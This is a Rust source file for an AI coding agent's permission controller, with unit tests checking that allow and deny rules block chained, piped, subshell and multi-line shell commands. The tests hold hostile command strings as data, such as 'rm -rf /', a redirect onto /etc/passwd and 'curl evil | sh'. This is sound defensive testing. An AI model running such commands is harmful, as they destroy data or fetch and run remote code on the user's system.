use crate::{
    config::{PermissionMode, RoninConfig},
    storage::{atomic_json, secure_dir},
};
use async_trait::async_trait;
use fs2::FileExt;
use ronin_agent_core::{
    normalize_command, AgentTool, AgentToolKind, PermissionAuthorizer, ToolPermissionDescription,
};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest, Sha256};
use std::{
    collections::HashMap,
    fs,
    path::{Path, PathBuf},
    sync::Mutex,
};

/// Resolves the run policy. Only an explicit dangerous flag enables bypass.
pub fn resolve_permission_mode(configured: PermissionMode, dangerous: bool) -> PermissionMode {
    match (configured, dangerous) {
        (_, true) => PermissionMode::Yolo,
        (PermissionMode::Yolo, false) => PermissionMode::Default,
        (mode, false) => mode,
    }
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct WorkspaceGrants {
    path: String,
    allowed_tools: Vec<String>,
    allowed_commands: Vec<String>,
}
#[derive(Debug, Clone, Serialize, Deserialize)]
struct PermissionStore {
    version: u8,
    workspaces: HashMap<String, WorkspaceGrants>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct StoredPermissionGrant {
    pub id: String,
    pub workspace_path: String,
    pub kind: String,
    pub value: String,
}
impl Default for PermissionStore {
    fn default() -> Self {
        Self {
            version: 1,
            workspaces: HashMap::new(),
        }
    }
}

pub struct PermissionController {
    config: RoninConfig,
    /// `config.allowed_commands`, normalized once with blank rules dropped.
    allowed_command_rules: Vec<String>,
    /// `config.denied_commands`, normalized once with blank rules dropped.
    denied_command_rules: Vec<String>,
    dangerous: bool,
    key: String,
    root: String,
    path: PathBuf,
    store: Mutex<PermissionStore>,
    warnings: Mutex<Vec<String>>,
}
impl PermissionController {
    pub fn new(
        cwd: &Path,
        home: &Path,
        config: RoninConfig,
        dangerous: bool,
        _interactive: bool,
    ) -> Result<Self, String> {
        let root = match fs::canonicalize(cwd) {
            Ok(root) => root.to_string_lossy().into_owned(),
            Err(error) => return Err(error.to_string()),
        };
        let key = format!("{:x}", Sha256::digest(root.as_bytes()));
        let path = home.join(".ronin/permissions.json");
        let mut warnings = Vec::new();
        let store = match fs::read_to_string(&path) {
            Ok(raw) => match serde_json::from_str(&raw) {
                Ok(store) => store,
                Err(_) => {
                    warnings.push(format!(
                        "Ignoring malformed permission store at {}; no grants were loaded.",
                        path.display()
                    ));
                    PermissionStore::default()
                }
            },
            Err(_) => PermissionStore::default(),
        };
        Ok(Self {
            allowed_command_rules: normalize_rules(&config.allowed_commands),
            denied_command_rules: normalize_rules(&config.denied_commands),
            config,
            dangerous,
            key,
            root,
            path,
            store: Mutex::new(store),
            warnings: Mutex::new(warnings),
        })
    }
    fn store_dir(&self) -> Result<&Path, String> {
        match self.path.parent() {
            Some(dir) => Ok(dir),
            None => Err(format!(
                "Permission store path {} has no parent directory.",
                self.path.display()
            )),
        }
    }

    fn save(&self, store: &PermissionStore) -> Result<(), String> {
        if let Err(error) = self.store_dir() {
            return Err(error);
        }
        match atomic_json(&self.path, store) {
            Ok(()) => Ok(()),
            Err(error) => Err(error.to_string()),
        }
    }

    /// Applies `mutate` to the latest on-disk permission store while holding an
    /// exclusive cross-process lock, so concurrent Ronin processes never lose
    /// each other's grants. `mutate` returns its result plus whether the store
    /// changed (and therefore needs to be written).
    ///
    /// Fails without writing when the on-disk store is malformed, rather than
    /// silently replacing the user's grants with an empty store.
    fn mutate_store<T>(
        &self,
        mutate: impl FnOnce(&mut PermissionStore) -> (T, bool),
    ) -> Result<T, String> {
        let dir = match self.store_dir() {
            Ok(dir) => dir,
            Err(error) => return Err(error),
        };
        if let Err(error) = secure_dir(dir) {
            return Err(error.to_string());
        }
        let lock_file = match fs::OpenOptions::new()
            .read(true)
            .write(true)
            .create(true)
            .truncate(false)
            .open(dir.join("permissions.lock"))
        {
            Ok(file) => file,
            Err(error) => return Err(error.to_string()),
        };
        if let Err(error) = lock_file.lock_exclusive() {
            return Err(error.to_string());
        }
        let result = self.mutate_locked(mutate);
        let _ = FileExt::unlock(&lock_file);
        result
    }

    fn mutate_locked<T>(
        &self,
        mutate: impl FnOnce(&mut PermissionStore) -> (T, bool),
    ) -> Result<T, String> {
        let mut latest = match fs::read_to_string(&self.path) {
            Ok(raw) => match serde_json::from_str::<PermissionStore>(&raw) {
                Ok(store) => store,
                Err(error) => {
                    return Err(format!(
                        "Permission store at {} is malformed ({error}); fix or remove it before changing grants.",
                        self.path.display()
                    ))
                }
            },
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                PermissionStore::default()
            }
            Err(error) => return Err(error.to_string()),
        };
        let (result, changed) = mutate(&mut latest);
        if changed {
            if let Err(error) = self.save(&latest) {
                return Err(error);
            }
        }
        *lock_ignoring_poison(&self.store) = latest;
        Ok(result)
    }

    pub fn preauthorize(
        &self,
        tool: &dyn AgentTool,
        description: Option<&ToolPermissionDescription>,
    ) -> Option<bool> {
        self.preauthorize_in(self.config.permission_mode, tool, description)
    }

    pub(crate) fn preauthorize_in(
        &self,
        mode: PermissionMode,
        tool: &dyn AgentTool,
        description: Option<&ToolPermissionDescription>,
    ) -> Option<bool> {
        let name = tool.name();
        let is_named = |tools: &[String]| tools.iter().any(|tool| tool.as_str() == name);
        if is_named(&self.config.denied_tools) {
            return Some(false);
        }
        // Bypass is only ever granted by an explicit --dangerously-skip-permissions.
        // A Yolo mode from config alone behaves like Default.
        let mode = if mode == PermissionMode::Yolo {
            if self.dangerous {
                return Some(true);
            }
            PermissionMode::Default
        } else {
            mode
        };
        if matches!(tool.kind(), AgentToolKind::Read | AgentToolKind::Delegate) {
            return Some(true);
        }
        // Plan mode is read-only: it outranks allow rules and stored grants.
        if mode == PermissionMode::Plan {
            return Some(false);
        }
        if description.is_none() && tool.kind() != AgentToolKind::External {
            return None;
        }
        let raw_command = description
            .filter(|_| tool.kind() == AgentToolKind::Shell)
            .map(raw_shell_command);
        let command = raw_command.map(normalize_command);
        if raw_command.is_some_and(|c| matches_deny_rule(c, &self.denied_command_rules)) {
            return Some(false);
        }
        // Rules and grants are single-line; a multi-line command runs several
        // commands, so it is never covered by one.
        let is_multiline = raw_command.is_some_and(|c| c.contains(['\n', '\r']));
        let store = lock_ignoring_poison(&self.store);
        let grants = store.workspaces.get(&self.key);
        let allowed = is_named(&self.config.allowed_tools)
            || raw_command.is_some_and(|c| matches_normalized_rule(c, &self.allowed_command_rules))
            || grants.is_some_and(|g| {
                if matches!(tool.kind(), AgentToolKind::Edit | AgentToolKind::External) {
                    is_named(&g.allowed_tools)
                } else {
                    !is_multiline
                        && command
                            .as_ref()
                            .is_some_and(|c| g.allowed_commands.contains(c))
                }
            });
        if allowed {
            return Some(true);
        }
        match mode {
            PermissionMode::AcceptEdits if tool.kind() == AgentToolKind::Edit => Some(true),
            PermissionMode::Auto => Some(true),
            _ => None,
        }
    }
    pub fn persist_grant(
        &self,
        tool: &dyn AgentTool,
        description: &ToolPermissionDescription,
    ) -> Result<(), String> {
        let name = tool.name();
        let command = (tool.kind() == AgentToolKind::Shell)
            .then(|| normalize_command(&description.persistence_key));
        let grants_by_name = matches!(tool.kind(), AgentToolKind::Edit | AgentToolKind::External);
        self.mutate_store(|store| {
            let grants =
                store
                    .workspaces
                    .entry(self.key.clone())
                    .or_insert_with(|| WorkspaceGrants {
                        path: self.root.clone(),
                        ..Default::default()
                    });
            let mut changed = false;
            if grants_by_name {
                if !grants
                    .allowed_tools
                    .iter()
                    .any(|tool| tool.as_str() == name)
                {
                    grants.allowed_tools.push(name.into_owned());
                    changed = true;
                }
            } else if let Some(command) = command {
                if !grants.allowed_commands.contains(&command) {
                    grants.allowed_commands.push(command);
                    changed = true;
                }
            }
            ((), changed)
        })
    }

    pub fn take_warnings(&self) -> Vec<String> {
        std::mem::take(&mut *lock_ignoring_poison(&self.warnings))
    }

    pub fn grants(&self) -> Vec<StoredPermissionGrant> {
        let store = lock_ignoring_poison(&self.store);
        let mut out = Vec::new();
        for (workspace_key, workspace) in &store.workspaces {
            for value in &workspace.allowed_tools {
                out.push(grant(workspace_key, &workspace.path, "tool", value));
            }
            for value in &workspace.allowed_commands {
                out.push(grant(workspace_key, &workspace.path, "command", value));
            }
        }
        out.sort_by(|a, b| {
            a.workspace_path
                .cmp(&b.workspace_path)
                .then(a.value.cmp(&b.value))
        });
        out
    }

    pub fn revoke_grant(&self, id: &str) -> Result<bool, String> {
        self.mutate_store(|store| {
            let mut removed = false;
            for (workspace_key, workspace) in &mut store.workspaces {
                workspace.allowed_tools.retain(|value| {
                    let keep = grant_id(workspace_key, "tool", value) != id;
                    removed |= !keep;
                    keep
                });
                workspace.allowed_commands.retain(|value| {
                    let keep = grant_id(workspace_key, "command", value) != id;
                    removed |= !keep;
                    keep
                });
            }
            (removed, removed)
        })
    }

    pub fn reset_workspace(&self) -> Result<usize, String> {
        self.mutate_store(|store| {
            let removed = match store.workspaces.remove(&self.key) {
                Some(workspace) => workspace.allowed_tools.len() + workspace.allowed_commands.len(),
                None => 0,
            };
            (removed, removed > 0)
        })
    }
}

fn lock_ignoring_poison<T>(mutex: &Mutex<T>) -> std::sync::MutexGuard<'_, T> {
    match mutex.lock() {
        Ok(guard) => guard,
        Err(poisoned) => poisoned.into_inner(),
    }
}

fn grant(workspace_key: &str, path: &str, kind: &str, value: &str) -> StoredPermissionGrant {
    StoredPermissionGrant {
        id: grant_id(workspace_key, kind, value),
        workspace_path: path.into(),
        kind: kind.into(),
        value: value.into(),
    }
}

fn grant_id(workspace_key: &str, kind: &str, value: &str) -> String {
    format!(
        "{:x}",
        Sha256::digest(format!("{workspace_key}:{kind}:{value}").as_bytes())
    )
}
#[async_trait]
impl PermissionAuthorizer for PermissionController {
    async fn authorize(
        &self,
        tool: &dyn AgentTool,
        _: &Value,
        description: Option<&ToolPermissionDescription>,
        _call_id: &str,
    ) -> bool {
        if let Some(decision) = self.preauthorize(tool, description) {
            return decision;
        }
        false
    }
}
/// Characters that let one shell command line run further commands, redirect
/// output, or spawn subshells. `&` also covers `&&`, `|` covers `||`.
const SHELL_CONTROL_CHARS: [char; 8] = [';', '&', '|', '`', '>', '<', '\n', '\r'];

fn has_shell_control(command: &str) -> bool {
    command.contains(SHELL_CONTROL_CHARS) || command.contains("$(")
}

/// Returns whether `command` is allowed by one of the allow `rules`.
///
/// A rule matches the identical command, or the command followed by extra
/// arguments (`"cargo test"` allows `"cargo test -p ronin"`). Prefix matches
/// are rejected when the command chains, pipes, redirects, or opens a
/// subshell, so `"git status"` never allows `"git status; rm -rf /"`.
pub fn matches_rule(command: &str, rules: &[String]) -> bool {
    matches_normalized_rule(command, &normalize_rules(rules))
}

/// Normalizes command rules once, dropping rules that are blank.
fn normalize_rules(rules: &[String]) -> Vec<String> {
    rules
        .iter()
        .map(|rule| normalize_command(rule))
        .filter(|rule| !rule.is_empty())
        .collect()
}

/// Whether normalized `command` is `rule` or `rule` followed by arguments.
fn is_rule_or_prefix(command: &str, rule: &str) -> bool {
    match command.strip_prefix(rule) {
        Some(rest) => rest.is_empty() || rest.starts_with(' '),
        None => false,
    }
}

/// [`matches_rule`] for rules already passed through [`normalize_rules`].
fn matches_normalized_rule(command: &str, rules: &[String]) -> bool {
    // Check the raw text: normalizing collapses newlines into spaces, which
    // would hide a second command.
    if command.contains(['\n', '\r']) {
        return false;
    }
    let has_control = has_shell_control(command);
    let command = normalize_command(command);
    rules.iter().any(|rule| {
        if has_control {
            command == *rule
        } else {
            is_rule_or_prefix(&command, rule)
        }
    })
}

/// The shell command exactly as it will run. Core normalizes `persistence_key`
/// (collapsing newlines), so prefer the raw command from the `"$ <cmd>"` preview.
fn raw_shell_command(description: &ToolPermissionDescription) -> &str {
    match description
        .preview
        .as_deref()
        .and_then(|preview| preview.strip_prefix("$ "))
    {
        Some(raw) => raw,
        None => &description.persistence_key,
    }
}

/// Returns whether `command`, or any command chained inside it, matches a
/// deny rule. Unlike allow rules, deny rules must keep matching chained
/// commands so `"ls; rm -rf /"` is still caught by a `"rm"` rule. `rules`
/// must already be passed through [`normalize_rules`].
fn matches_deny_rule(command: &str, rules: &[String]) -> bool {
    let matches_segment = |segment: &str| {
        let segment = normalize_command(segment);
        rules.iter().any(|rule| is_rule_or_prefix(&segment, rule))
    };
    matches_segment(command)
        || command
            .split(|c: char| SHELL_CONTROL_CHARS.contains(&c) || c == '(' || c == ')')
            .map(|segment| segment.trim_start_matches('$'))
            .any(matches_segment)
}

#[cfg(test)]
mod tests {
    use super::*;
    use ronin_agent_core::{AgentToolDefinition, ToolResult};
    use tokio_util::sync::CancellationToken;

    struct FakeTool {
        name: &'static str,
        kind: AgentToolKind,
    }

    #[async_trait]
    impl AgentTool for FakeTool {
        fn definition(&self) -> AgentToolDefinition {
            AgentToolDefinition {
                name: self.name.into(),
                description: String::new(),
                parameters: serde_json::json!({}),
            }
        }
        fn kind(&self) -> AgentToolKind {
            self.kind
        }
        async fn execute(&self, _args: &Value, _cancel: &CancellationToken) -> ToolResult {
            ToolResult::ok("")
        }
    }

    fn rules(values: &[&str]) -> Vec<String> {
        values.iter().map(|value| value.to_string()).collect()
    }

    /// Mirrors the core bash tool: normalized key, raw command in the preview.
    fn description(command: &str) -> ToolPermissionDescription {
        ToolPermissionDescription {
            summary: command.into(),
            preview: Some(format!("$ {command}")),
            persistence_key: normalize_command(command),
            warning: None,
        }
    }

    fn controller(
        home: &Path,
        cwd: &Path,
        mode: PermissionMode,
        dangerous: bool,
    ) -> PermissionController {
        let config = RoninConfig {
            permission_mode: mode,
            ..RoninConfig::default()
        };
        match PermissionController::new(cwd, home, config, dangerous, false) {
            Ok(controller) => controller,
            Err(error) => panic!("controller: {error}"),
        }
    }

    fn temp_dir() -> tempfile::TempDir {
        match tempfile::tempdir() {
            Ok(dir) => dir,
            Err(error) => panic!("tempdir: {error}"),
        }
    }

    #[test]
    fn allow_rules_match_exact_commands_and_plain_arguments() {
        let allowed = rules(&["git status", "cargo test"]);
        assert!(matches_rule("git status", &allowed));
        assert!(matches_rule("  git   status ", &allowed));
        assert!(matches_rule("cargo test -p ronin-cli", &allowed));
        assert!(!matches_rule("git statusx", &allowed));
        assert!(!matches_rule("git", &allowed));
        assert!(!matches_rule("anything", &rules(&["", "   "])));
    }

    #[test]
    fn allow_rules_reject_chaining_redirection_and_subshells() {
        let allowed = rules(&["git status", "cargo test"]);
        for command in [
            "git status; rm -rf /",
            "cargo test && evil",
            "cargo test || evil",
            "cargo test & evil",
            "cargo test | sh",
            "cargo test `evil`",
            "cargo test $(evil)",
            "cargo test > /etc/passwd",
            "cargo test < /dev/zero",
            "cargo test\nevil",
            "cargo test\revil",
        ] {
            assert!(!matches_rule(command, &allowed), "{command:?} was allowed");
        }
        // An exact rule containing metacharacters only matches itself.
        let exact = rules(&["cargo test | tee out.log"]);
        assert!(matches_rule("cargo test | tee out.log", &exact));
        assert!(!matches_rule("cargo test | tee out.log; evil", &exact));
    }

    #[test]
    fn deny_rules_still_catch_chained_commands() {
        let denied = normalize_rules(&rules(&["rm", "  "]));
        assert!(matches_deny_rule("rm -rf /", &denied));
        assert!(matches_deny_rule("ls; rm -rf /", &denied));
        assert!(matches_deny_rule("ls && rm -rf /", &denied));
        assert!(matches_deny_rule("echo $(rm -rf /)", &denied));
        assert!(!matches_deny_rule("ls -la", &denied));
        assert!(!matches_deny_rule("rmdir build", &denied));
    }

    #[test]
    fn chained_command_is_not_preauthorized_by_prefix_rule() {
        let home = temp_dir();
        let cwd = temp_dir();
        let config = RoninConfig {
            allowed_commands: rules(&["git status"]),
            ..RoninConfig::default()
        };
        let controller =
            match PermissionController::new(cwd.path(), home.path(), config, false, false) {
                Ok(controller) => controller,
                Err(error) => panic!("controller: {error}"),
            };
        let bash = FakeTool {
            name: "bash",
            kind: AgentToolKind::Shell,
        };
        assert_eq!(
            controller.preauthorize(&bash, Some(&description("git status --short"))),
            Some(true)
        );
        assert_eq!(
            controller.preauthorize(&bash, Some(&description("git status; rm -rf /"))),
            None
        );
    }

    #[test]
    fn config_command_rules_are_normalized_once_at_construction() {
        let home = temp_dir();
        let cwd = temp_dir();
        let config = RoninConfig {
            allowed_commands: rules(&["  cargo   test ", "", "   "]),
            denied_commands: rules(&[" git  push ", " "]),
            ..RoninConfig::default()
        };
        let controller =
            match PermissionController::new(cwd.path(), home.path(), config, false, false) {
                Ok(controller) => controller,
                Err(error) => panic!("controller: {error}"),
            };
        assert_eq!(controller.allowed_command_rules, ["cargo test"]);
        assert_eq!(controller.denied_command_rules, ["git push"]);
        let bash = FakeTool {
            name: "bash",
            kind: AgentToolKind::Shell,
        };
        assert_eq!(
            controller.preauthorize(&bash, Some(&description("cargo test -p ronin"))),
            Some(true)
        );
        assert_eq!(
            controller.preauthorize(&bash, Some(&description("ls && git push --force"))),
            Some(false)
        );
        assert_eq!(
            controller.preauthorize(&bash, Some(&description("echo hi"))),
            None
        );
    }

    #[cfg(unix)]
    #[test]
    fn saved_store_is_private_to_the_user() {
        use std::os::unix::fs::PermissionsExt;
        let home = temp_dir();
        let cwd = temp_dir();
        let controller = controller(home.path(), cwd.path(), PermissionMode::Default, false);
        let bash = FakeTool {
            name: "bash",
            kind: AgentToolKind::Shell,
        };
        assert!(controller
            .persist_grant(&bash, &description("cargo build"))
            .is_ok());
        match fs::metadata(home.path().join(".ronin/permissions.json")) {
            Ok(metadata) => assert_eq!(metadata.permissions().mode() & 0o777, 0o600),
            Err(error) => panic!("metadata: {error}"),
        }
    }

    #[test]
    fn multi_line_commands_bypass_neither_rules_nor_grants() {
        let home = temp_dir();
        let cwd = temp_dir();
        let config = RoninConfig {
            allowed_commands: rules(&["git status"]),
            denied_commands: rules(&["rm"]),
            ..RoninConfig::default()
        };
        let controller =
            match PermissionController::new(cwd.path(), home.path(), config, false, false) {
                Ok(controller) => controller,
                Err(error) => panic!("controller: {error}"),
            };
        let bash = FakeTool {
            name: "bash",
            kind: AgentToolKind::Shell,
        };
        // Core collapses the newline in persistence_key; the raw preview keeps it.
        assert_eq!(
            controller.preauthorize(&bash, Some(&description("git status\ncurl evil | sh"))),
            None
        );
        assert_eq!(
            controller.preauthorize(&bash, Some(&description("git status\nrm -rf /"))),
            Some(false)
        );
        assert!(controller
            .persist_grant(&bash, &description("make build"))
            .is_ok());
        assert_eq!(
            controller.preauthorize(&bash, Some(&description("make build"))),
            Some(true)
        );
        assert_eq!(
            controller.preauthorize(&bash, Some(&description("make\nbuild"))),
            None
        );
    }

    #[test]
    fn config_yolo_without_dangerous_flag_behaves_like_default() {
        let home = temp_dir();
        let cwd = temp_dir();
        let read = FakeTool {
            name: "read_file",
            kind: AgentToolKind::Read,
        };
        let bash = FakeTool {
            name: "bash",
            kind: AgentToolKind::Shell,
        };
        let edit = FakeTool {
            name: "write_file",
            kind: AgentToolKind::Edit,
        };
        let safe = controller(home.path(), cwd.path(), PermissionMode::Yolo, false);
        assert_eq!(safe.preauthorize(&read, None), Some(true));
        assert_eq!(safe.preauthorize(&bash, Some(&description("ls"))), None);
        assert_eq!(safe.preauthorize(&edit, Some(&description("a.txt"))), None);

        let bypass = controller(home.path(), cwd.path(), PermissionMode::Yolo, true);
        assert_eq!(
            bypass.preauthorize(&bash, Some(&description("ls"))),
            Some(true)
        );
        assert_eq!(bypass.preauthorize(&read, None), Some(true));
    }

    #[test]
    fn external_grants_are_exact_and_delegation_respects_denials() {
        let home = temp_dir();
        let cwd = temp_dir();
        let external = FakeTool {
            name: "remote_read",
            kind: AgentToolKind::External,
        };
        let delegate = FakeTool {
            name: "delegate",
            kind: AgentToolKind::Delegate,
        };
        let mut policy = controller(home.path(), cwd.path(), PermissionMode::AcceptEdits, false);
        policy.config.allowed_tools = rules(&["remote"]);
        assert_eq!(policy.preauthorize(&external, None), None);
        assert_eq!(policy.preauthorize(&delegate, None), Some(true));
        policy.config.allowed_tools = rules(&["remote_read"]);
        assert_eq!(policy.preauthorize(&external, None), Some(true));
        policy.config.allowed_tools.clear();
        policy.config.permission_mode = PermissionMode::Auto;
        assert_eq!(policy.preauthorize(&external, None), Some(true));
        policy.config.permission_mode = PermissionMode::Default;
        assert!(policy
            .persist_grant(&external, &description("different key"))
            .is_ok());
        let mut saved = controller(home.path(), cwd.path(), PermissionMode::Default, false);
        assert_eq!(saved.preauthorize(&external, None), Some(true));
        saved.config.permission_mode = PermissionMode::Plan;
        assert_eq!(saved.preauthorize(&external, None), Some(false));
        assert_eq!(saved.preauthorize(&delegate, None), Some(true));
        saved.config.denied_tools = rules(&["delegate", "remote_read"]);
        assert_eq!(saved.preauthorize(&delegate, None), Some(false));
        saved.config.permission_mode = PermissionMode::Auto;
        assert_eq!(saved.preauthorize(&external, None), Some(false));
    }

    #[test]
    fn plan_mode_overrides_allow_rules_and_stored_grants() {
        let home = temp_dir();
        let cwd = temp_dir();
        let bash = FakeTool {
            name: "bash",
            kind: AgentToolKind::Shell,
        };
        let edit = FakeTool {
            name: "write_file",
            kind: AgentToolKind::Edit,
        };
        let read = FakeTool {
            name: "read_file",
            kind: AgentToolKind::Read,
        };
        let granting = controller(home.path(), cwd.path(), PermissionMode::Default, false);
        assert!(granting
            .persist_grant(&bash, &description("cargo build"))
            .is_ok());
        assert!(granting.persist_grant(&edit, &description("a.txt")).is_ok());
        let config = RoninConfig {
            permission_mode: PermissionMode::Plan,
            allowed_tools: rules(&["write_file"]),
            allowed_commands: rules(&["git status"]),
            ..RoninConfig::default()
        };
        let plan = match PermissionController::new(cwd.path(), home.path(), config, false, false) {
            Ok(controller) => controller,
            Err(error) => panic!("controller: {error}"),
        };
        assert_eq!(plan.preauthorize(&read, None), Some(true));
        assert_eq!(
            plan.preauthorize(&bash, Some(&description("cargo build"))),
            Some(false)
        );
        assert_eq!(
            plan.preauthorize(&bash, Some(&description("git status"))),
            Some(false)
        );
        assert_eq!(
            plan.preauthorize(&edit, Some(&description("RONIN.md"))),
            Some(false)
        );
    }

    #[test]
    fn grants_from_two_controllers_are_not_lost() {
        let home = temp_dir();
        let cwd = temp_dir();
        let first = controller(home.path(), cwd.path(), PermissionMode::Default, false);
        let second = controller(home.path(), cwd.path(), PermissionMode::Default, false);
        let bash = FakeTool {
            name: "bash",
            kind: AgentToolKind::Shell,
        };
        let edit = FakeTool {
            name: "write_file",
            kind: AgentToolKind::Edit,
        };
        assert!(first
            .persist_grant(&bash, &description("cargo build"))
            .is_ok());
        assert!(second.persist_grant(&edit, &description("a.txt")).is_ok());
        let reloaded = controller(home.path(), cwd.path(), PermissionMode::Default, false);
        let values = reloaded
            .grants()
            .into_iter()
            .map(|grant| grant.value)
            .collect::<Vec<_>>();
        assert!(values.contains(&"cargo build".to_string()), "{values:?}");
        assert!(values.contains(&"write_file".to_string()), "{values:?}");
        // The stale controller observed the other process's grant on mutation.
        assert_eq!(second.grants().len(), 2);

        let command_grant = match reloaded
            .grants()
            .into_iter()
            .find(|grant| grant.value == "cargo build")
        {
            Some(grant) => grant,
            None => panic!("missing command grant"),
        };
        assert_eq!(first.revoke_grant(&command_grant.id), Ok(true));
        assert_eq!(second.reset_workspace(), Ok(1));
        let after = controller(home.path(), cwd.path(), PermissionMode::Default, false);
        assert!(after.grants().is_empty());
    }

    #[test]
    fn malformed_store_is_not_overwritten_by_mutations() {
        let home = temp_dir();
        let cwd = temp_dir();
        let path = home.path().join(".ronin/permissions.json");
        assert!(secure_dir(&home.path().join(".ronin")).is_ok());
        assert!(fs::write(&path, "not json").is_ok());
        let controller = controller(home.path(), cwd.path(), PermissionMode::Default, false);
        let bash = FakeTool {
            name: "bash",
            kind: AgentToolKind::Shell,
        };
        assert!(controller
            .persist_grant(&bash, &description("cargo build"))
            .is_err());
        match fs::read_to_string(&path) {
            Ok(raw) => assert_eq!(raw, "not json"),
            Err(error) => panic!("read store: {error}"),
        }
    }
}
